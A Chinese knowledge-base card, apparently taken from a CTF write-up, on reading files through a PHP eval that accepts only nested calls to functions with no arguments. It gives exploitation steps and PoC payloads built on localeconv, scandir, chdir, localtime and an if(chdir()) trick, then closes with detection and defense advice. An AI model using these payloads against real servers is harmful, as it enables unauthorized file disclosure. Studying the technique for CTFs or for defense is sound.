---
id: web-php-rce-no-param-nested-localtime-dot-readfile
title: PHP 无参嵌套函数限制下的目录上跳读文件：localtime 秒值 46 取点号与 if(chdir()) 单表达式续读
type: scenario
domain: web
path: web/php/rce
technique: php-no-param-nested-localtime-dot-file-read
tags:
- php
- rce
- no-parameter
- regex-bypass
- localtime
- localeconv
- scandir
- chdir
- readfile
- file-read
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1270
  verified_at: '2026-12-14T20:11:59+08:00'
  notes: 已对照原文与图01-14核对：严格嵌套无参正则 ;===preg_replace('/[a-z]+\((?R)?\)/') 与黑名单 et|na|nt|...、pos(localeconv()) 取点号、chr(pos(localtime(time(chdir(next(scandir(pos(localeconv())))))))) 秒数46取点、if(chdir(...))readfile(...) 单表达式三处 PoC 及回显截图均一致；PHP 7.1.13/Windows 为测试环境，未设受影响版本；PoC 未在本机复跑，PHP 8 多余实参行为为推断。
url: /docs/web/php/rce/web-php-rce-no-param-nested-localtime-dot-readfile/
draft: false
kb_aliases:
- localtime 秒数构造点号
- chr(pos(localtime(time(chdir(...)))))
- if(chdir(next(scandir(pos(localeconv())))))
- readfile(end(scandir(pos(localeconv()))))
- 嵌套无参函数读上级目录
- pos(localeconv()) 取当前目录
---

## 一句话结论

当 eval 前的校验要求输入只能由“小写字母函数名的无参嵌套调用”组成（`';' === preg_replace('/[a-z]+\((?R)?\)/', NULL, $code)` 且带函数名子串黑名单）时，多条语句会因剩余多个分号而失败；可用 `pos(localeconv())` 取 `.`、`scandir`+`end`/`next`+`chdir` 枚举并上跳目录，读上级目录时再用 `chr(pos(localtime(time(chdir(...)))))` 在每分钟第 46 秒把秒数 46 转成 `.`，或用 `if(chdir(...))readfile(...);` 让条件与后续调用被正则整体吞掉、只剩一个分号，从而在单表达式内完成上跳与读取。

## 原理

- 正则 `[a-z]+\((?R)?\)` 匹配“小写函数名+括号”，`(?R)` 递归匹配括号内的同类调用，因此 `echo(readfile(end(scandir(...))));` 这类整条嵌套链会被整体替换为空；替换后必须恰好剩下一个 `;`。若写两条语句（`chdir(...);readfile(...);`），会剩下两个 `;`，校验失败——这是本场景与“允许分号语句”的字符白名单场景的关键区别。
- `if` 同样由小写字母组成：`if(chdir(...))` 中的 `if(` 会作为“函数名+括号”开始匹配，括号内的 `chdir(...)` 由 `(?R)` 递归匹配，整个条件被一并删除；`if(chdir(next(scandir(pos(localeconv())))))readfile(end(scandir(pos(localeconv()))));` 因此只剩 `;` 通过校验。PHP 执行时 `chdir` 成功返回 1（真），`if` 分支执行 `readfile`，在切换后的目录读取文件。
- `localeconv()` 返回本地化数字格式数组，首元素 `decimal_point` 通常是 `.`；`pos()` 是 `current()` 的别名，取数组第一个元素得到字符串 `.`（黑名单含子串 `nt`，会命中 `current`，故用 `pos`）。
- `scandir('.')` 列出当前目录，数组前两项是 `.` 与 `..`：`end()` 取最后一项（目录中按字母序最后一个条目），`next()` 取第二项 `..`；`chdir('..')` 切到上级目录并返回布尔值。
- `chdir` 返回 1 而不是 `.`，无法直接再作为 `scandir` 的参数；`localtime()` 默认以当前时间为时间戳，返回数组首元素为当前秒数（0-59）。`time()` 在测试环境（PHP 7）中忽略多余实参、返回当前时间戳，同时其参数位上的 `chdir(...)` 作为副作用被执行——于是 `chr(pos(localtime(time(chdir(next(scandir(pos(localeconv()))))))))` 在秒数为 46 的瞬间返回 `chr(46)` 即 `.`，可继续 `scandir` 读取上级目录。
- 为什么成立：校验器只做“文本形状”过滤，放行了大量无参内建函数及其嵌套；这些函数组合本身能完成目录枚举、切换与文件读取。原文该场景最终只能读取文件，未进一步升级为命令执行。

## 触发条件

- 存在 `eval($_POST[...])` / `eval($_GET[...])` 等动态求值入口；
- 前置校验只允许无参嵌套调用（如 `';' === preg_replace('/[a-z]+\((?R)?\)/', NULL, $code)`），多条语句无法通过；
- 附加函数名黑名单（如子串 `et|na|nt|strlen|info|path|rand|dec|bin|hex|oct|pi|exp|log`），使 `current`、`getenv` 等不可用；
- `localeconv`、`scandir`、`pos`、`end`、`next`、`chdir`、`readfile`、`localtime`、`time`、`chr` 未被 `disable_functions` 禁用；目标进程对目标文件有读权限且 `open_basedir` 未阻断。

## 利用步骤

1. 读当前目录最后一个文件：`readfile(end(scandir(pos(localeconv()))));`，确认 `.` 可构造、`readfile` 可回显。
2. 上跳：`chdir(next(scandir(pos(localeconv()))))`（`next` 取 `..`）。
3. 需要再取 `.` 时二选一：
   - 时间法：`echo(readfile(end(scandir(chr(pos(localtime(time(chdir(next(scandir(pos(localeconv()))))))))))));`，在每分钟第 46 秒发送请求（`localtime` 取到的秒数恰为 46）；
   - 条件法：`if(chdir(next(scandir(pos(localeconv())))))readfile(end(scandir(pos(localeconv()))));`，无需等待，一次请求完成上跳与读取。
4. 目标文件不在目录末尾时，用 `next(next(scandir(...)))` 等按位置取第 n 项；注意 `print_r`/`var_dump` 等含下划线或黑名单子串的函数在该校验下不可用，无法直接回显整个目录数组。

## PoC

```php
// 服务端校验形态
if (';' === preg_replace('/[a-z]+\((?R)?\)/', NULL, $code)) {
    if (!preg_match('/et|na|nt|strlen|info|path|rand|dec|bin|hex|oct|pi|exp|log/i', $code)) {
        eval($code);
    }
}
```

```php
// 读当前目录最后一个文件
readfile(end(scandir(pos(localeconv()))));

// 上跳并在秒数=46 时读上级目录最后一个文件
echo(readfile(end(scandir(chr(pos(localtime(time(chdir(next(scandir(pos(localeconv()))))))))))));

// 单表达式上跳+读取（利用 if 被正则整体吞掉、chdir 返回真值）
if(chdir(next(scandir(pos(localeconv())))))readfile(end(scandir(pos(localeconv()))));
```

原文在测试环境（PHP 7、Windows）中三种 payload 均有回显截图：分别读取到同目录源码与上级目录的 flag 文件。

## 变体与关联

- 点号的其它构造：`current(localeconv())`（`current` 未被禁时）、phpversion 数学链、`chr(strrev(uniqid()))` 概率链，见 [[web-php-rce-no-param-localeconv-scandir-chdir]]、[[web-php-rce-no-quote-dot-construction-phpversion-crypt]]、[[web-php-rce-no-param-blacklist-fuzz-uniqid-dot-race]]。
- 同类“把 chdir 塞进其它无参函数参数位以节省语句”的技巧：uniqid 概率卡中的 `uniqid(chdir(...))`；本卡是 `time(chdir(...))`，并把秒数直接当作点号的 ASCII 值。
- 外部数据入口（请求头/变量/会话）见 [[web-php-rce-no-param-header-channel-end-array-shift]]、[[web-php-rce-no-param-get-defined-vars]]、[[web-php-rce-hex2bin-session-id-code]]。
- 边界：`time()` 接收多余参数在 PHP 7 测试环境可用，PHP 8 对内置函数多余参数更严格（可能抛 ArgumentCountError），时间法失效时改用 `if` 条件法；`end(scandir(...))` 的取项顺序受目录内容影响；`open_basedir` 或 `disable_functions` 会使链中断。

## 检测与防御

- 检测：请求参数出现 `localeconv`、`scandir`、`chdir`、`localtime`、`readfile` 等无参函数长嵌套链；出现 `if(chdir(` 组合；同一参数在每分钟固定秒数附近重复请求（等待 46 秒的特征）。
- 防御：不要对用户输入 `eval`；用 AST 解析+函数白名单而非正则字符过滤；`disable_functions` 覆盖 `scandir`/`chdir`/`readfile`/`localtime`/`localeconv` 等；`open_basedir` 限定 Web 目录；Web 进程降权。
